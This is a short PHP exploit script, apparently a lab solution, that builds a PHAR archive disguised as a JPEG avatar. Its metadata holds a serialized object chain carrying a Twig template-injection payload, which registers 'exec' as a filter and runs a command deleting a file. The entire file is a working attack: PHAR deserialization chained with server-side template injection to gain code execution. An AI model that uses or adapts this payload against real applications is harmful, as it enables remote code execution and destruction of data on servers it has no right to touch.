<?php
class CustomTemplate {
    public $template_file_path;
}

class Blog {
    public $user;
    public $desc;
    public function __sleep() { return array("user", "desc"); }
}

$phar = new Phar('avatar.jpg');
$phar->startBuffering();
$phar->addFromString('x', 'x');
$phar->setStub("\xFF\xD8\xFF\xE0<?php __HALT_COMPILER(); ?>");
$twig_rce = '{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("rm /home/carlos/morale.txt")}}';
$blog = new Blog();
$blog->user = 'wiener';
$blog->desc = $twig_rce;

$object = new CustomTemplate();
$object->template_file_path = $blog;
$phar->setMetadata($object);

$phar->stopBuffering();
?>
